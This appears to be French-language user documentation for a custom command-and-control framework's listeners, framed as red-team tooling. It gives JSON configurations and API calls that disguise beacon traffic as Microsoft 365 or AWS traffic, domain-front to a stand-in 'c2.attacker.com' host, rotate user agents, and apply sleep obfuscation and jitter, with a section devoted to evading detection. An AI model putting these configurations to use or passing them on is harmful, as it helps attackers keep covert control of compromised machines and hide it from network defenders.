# Listeners Avancés - Documentation & Guide d'Utilisation

## 📚 Vue d'Ensemble

Vos listeners C2 ont été considérablement améliorés en s'inspirant de **Havoc Framework** et **Adaptix**. Voici les nouvelles fonctionnalités disponibles.

---

## 🚀 Nouvelles Fonctionnalités

### 1. **Profils Prédéfinis**
Les profils permettent de masquerader facilement votre trafic C2 comme du trafic légitime.

**Profils disponibles:**
- `amazon` - Masquerade AWS traffic
- `google` - Masquerade Google services
- `ms365` - Masquerade Microsoft 365
- `cloudflare` - Masquerade Cloudflare
- `custom` - Configuration entièrement personnalisée

### 2. **Configuration HTTP Avancée**
```json
{
  "http_config": {
    "method": "POST",
    "uris": ["/api/status", "/updates/check.php", "/sync"],
    "user_agents": [
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
      "curl/7.64.1"
    ],
    "headers": {
      "User-Agent": "Mozilla/5.0",
      "Accept": "*/*",
      "X-Beacon-Id": "beacon123"
    },
    "host_rotation": true
  }
}
```

### 3. **Gestion du Proxy**
```json
{
  "proxy_config": {
    "enabled": true,
    "proxy_type": "http",
    "host": "proxy.company.com",
    "port": 8080,
    "username": "user",
    "password": "pass"
  }
}
```

### 4. **SSL/TLS Avancé**
```json
{
  "ssl_config": {
    "use_ssl": true,
    "tls_version": "1.3",
    "verify_peer": false,
    "self_signed": true,
    "cipher_suites": [
      "ECDHE-RSA-AES256-GCM-SHA384",
      "ECDHE-RSA-AES128-GCM-SHA256"
    ]
  }
}
```

### 5. **Beacon Configuration**
```json
{
  "beacon_config": {
    "beacon_interval": 5,
    "jitter": 0.3,
    "max_retries": 3,
    "use_sleep_obfuscation": true,
    "sleep_obfuscation_type": "ekko"
  }
}
```

### 6. **Réponses HTTP Personnalisées**
```json
{
  "response_config": {
    "page_404": "<html><body>404 Not Found</body></html>",
    "page_error": "<html><body>500 Internal Server Error</body></html>",
    "page_payload": "<html><body>OK</body></html>",
    "response_headers": {
      "Content-Type": "text/html; charset=utf-8",
      "Server": "Apache/2.4.41"
    }
  }
}
```

### 7. **Domain Fronting**
```json
{
  "domain_fronting_config": {
    "enabled": true,
    "front_domain": "amazonaws.com",
    "real_domain": "c2.attacker.com",
    "domain_header": "Host"
  }
}
```

### 8. **Encryptage**
```json
{
  "encryption_config": {
    "encryption_type": "aes-256-gcm",
    "generate_key": true,
    "hmac_enabled": true
  }
}
```

---

## 📖 Guide d'Utilisation via API

### 1. Créer un Listener Basique

```bash
curl -X POST http://localhost:8000/api/listeners/ \
  -H "Content-Type: application/json" \
  -d '{
    "name": "Primary Listener",
    "protocol": "https",
    "host": "0.0.0.0",
    "port": 443,
    "profile": "ms365",
    "enabled": true,
    "use_ssl": true,
    "config": {
      "http_config": {
        "method": "POST",
        "uris": ["/api/v1/beacon", "/update/check"],
        "user_agents": ["Mozilla/5.0 (Windows NT 10.0; Win64; x64)"]
      }
    }
  }'
```

### 2. Appliquer un Profil Prédéfini

```bash
curl -X POST http://localhost:8000/api/listeners/profiles/apply/ms365/listener_abc123
```

### 3. Récupérer les Profils Disponibles

```bash
curl http://localhost:8000/api/listeners/profiles/list
```

### 4. Démarrer/Arrêter un Listener

```bash
# Démarrer
curl -X POST http://localhost:8000/api/listeners/listener_abc123/start

# Arrêter
curl -X POST http://localhost:8000/api/listeners/listener_abc123/stop

# Redémarrer
curl -X POST http://localhost:8000/api/listeners/listener_abc123/restart
```

### 5. Monitorer les Statistiques

```bash
# Statistiques d'un listener
curl http://localhost:8000/api/listeners/listener_abc123/stats

# Résumé global
curl http://localhost:8000/api/listeners/status/summary

# Historique
curl http://localhost:8000/api/listeners/history?limit=50
```

### 6. Obfuscation & Randomization

```bash
# User-Agent aléatoire
curl http://localhost:8000/api/listeners/listener_abc123/user-agent

# URI aléatoire
curl http://localhost:8000/api/listeners/listener_abc123/uri

# Headers personnalisés
curl http://localhost:8000/api/listeners/listener_abc123/headers
```

### 7. Exporter/Importer une Configuration

```bash
# Exporter
curl http://localhost:8000/api/listeners/listener_abc123/export > listener_config.json

# Importer
curl -X POST http://localhost:8000/api/listeners/import \
  -H "Content-Type: application/json" \
  -d @listener_config.json
```

### 8. Gestion des Erreurs

```bash
# Voir les erreurs
curl http://localhost:8000/api/listeners/listener_abc123/errors?limit=20

# Ajouter une erreur (pour logging)
curl -X POST http://localhost:8000/api/listeners/listener_abc123/errors/add \
  -H "Content-Type: application/json" \
  -d '{"message": "Connection timeout after 10s"}'
```

---

## 🔧 Exemples Complets

### Configuration MS365 Avancée

```json
{
  "name": "MS365 Listener",
  "protocol": "https",
  "host": "0.0.0.0",
  "port": 443,
  "profile": "ms365",
  "enabled": true,
  "use_ssl": true,
  "config": {
    "profile": "ms365",
    "http_config": {
      "method": "POST",
      "uris": [
        "/api/auth/token",
        "/autodiscover/metadata/messages",
        "/owa/autodiscover.xml",
        "/api/graph/me"
      ],
      "user_agents": [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "OutlookIos/5.0",
        "Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 6.1)"
      ],
      "headers": {
        "X-Office-Version": "365",
        "Accept": "*/*",
        "Accept-Language": "en-US,en;q=0.9"
      },
      "host_rotation": true
    },
    "response_config": {
      "page_404": "<html><body>404 Resource Not Found</body></html>",
      "page_error": "<html><body>500 Internal Server Error</body></html>",
      "page_payload": "<html><body>OK</body></html>"
    },
    "beacon_config": {
      "beacon_interval": 5,
      "jitter": 0.35,
      "max_retries": 5,
      "use_sleep_obfuscation": true,
      "sleep_obfuscation_type": "ekko"
    },
    "ssl_config": {
      "use_ssl": true,
      "tls_version": "1.3",
      "self_signed": true,
      "verify_peer": false
    },
    "encryption_config": {
      "encryption_type": "aes-256-gcm",
      "generate_key": true,
      "hmac_enabled": true
    },
    "domain_fronting_config": {
      "enabled": true,
      "front_domain": "office365.com",
      "real_domain": "c2.attacker.com"
    },
    "proxy_config": {
      "enabled": false
    }
  }
}
```

### Configuration Amazon AWS

```json
{
  "name": "AWS Listener",
  "protocol": "https",
  "host": "0.0.0.0",
  "port": 443,
  "profile": "amazon",
  "enabled": true,
  "use_ssl": true,
  "config": {
    "profile": "amazon",
    "http_config": {
      "method": "GET",
      "uris": [
        "/health",
        "/metadata/latest/meta-data",
        "/api/v1/ping"
      ],
      "user_agents": [
        "aws-cli/2.0.0",
        "Mozilla/5.0 (compatible; aws-cfn-bootstrap/1.3)"
      ],
      "headers": {
        "User-Agent": "aws-cfn-bootstrap/1.3"
      }
    },
    "beacon_config": {
      "beacon_interval": 10,
      "jitter": 0.2,
      "max_retries": 3
    },
    "domain_fronting_config": {
      "enabled": true,
      "front_domain": "amazonaws.com",
      "real_domain": "c2.attacker.com"
    }
  }
}
```

---

## 📊 Structure de Données - ListenerStats

Chaque listener fournit des statistiques détaillées :

```json
{
  "agents_connected": 5,
  "total_agents_seen": 12,
  "tasks_sent": 42,
  "tasks_completed": 40,
  "bytes_received": 1024000,
  "bytes_sent": 2048000,
  "start_time": "2026-04-01T10:30:45.123456",
  "uptime_seconds": 3600,
  "last_activity": "2026-04-01T11:30:45.123456",
  "errors_count": 2
}
```

---

## 🎯 Cas d'Usage

### 1. **Red Team Stealth**
- Utiliser profil `ms365` avec domain fronting
- Jitter 0.3-0.5 pour varier les patterns
- Sleep obfuscation sur tous les beacons

### 2. **Détection Evasion**
- Rotation d'User-Agents
- URIs multiples pour varier les patterns
- Headers personnalisés mimant trafic légitime

### 3. **Monitoring & Alerting**
- Suivre les statistiques en temps réel
- Logger les erreurs pour debugging
- Historique complet des opérations

### 4. **Multi-Listener Setup**
- Listener primaire sur HTTPS avec MS365 profile
- Listener secondaire sur HTTP avec Amazon profile
- Fallback listeners pour résilience

---

## 🔐 Meilleures Pratiques

1. **Toujours activer SSL/TLS** en production
2. **Générer les clés d'encryptage** automatiquement
3. **Appliquer des profils appropriés** (ne pas utiliser "custom" en opération)
4. **Monitorer les erreurs** pour détecter les problèmes
5. **Utiliser le jitter** pour masquer les patterns
6. **Domain fronting** pour contourner les mitigations
7. **Host rotation** pour varier les patterns

---

## 🛠️ Dépannage

### Erreur: "Port already in use"
```bash
# Vérifier les ports utilisés
netstat -tulpn | grep LISTEN
```

### Erreur: "SSL certificate validation failed"
```bash
# Générer auto-signé cert:
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 365 -nodes
```

### Listener reste "offline"
```bash
# Vérifier les erreurs
curl http://localhost:8000/api/listeners/listener_id/errors
```

---

## 📈 Métriques à Suivre

- **Uptime** des listeners
- **Nombre d'agents** connectés par listener
- **Taux de succès** des tasks
- **Latence** moyenne
- **Erreurs** et patterns d'erreurs

---

**Version:** 1.0.0  
**Dernière mise à jour:** Avril 2026
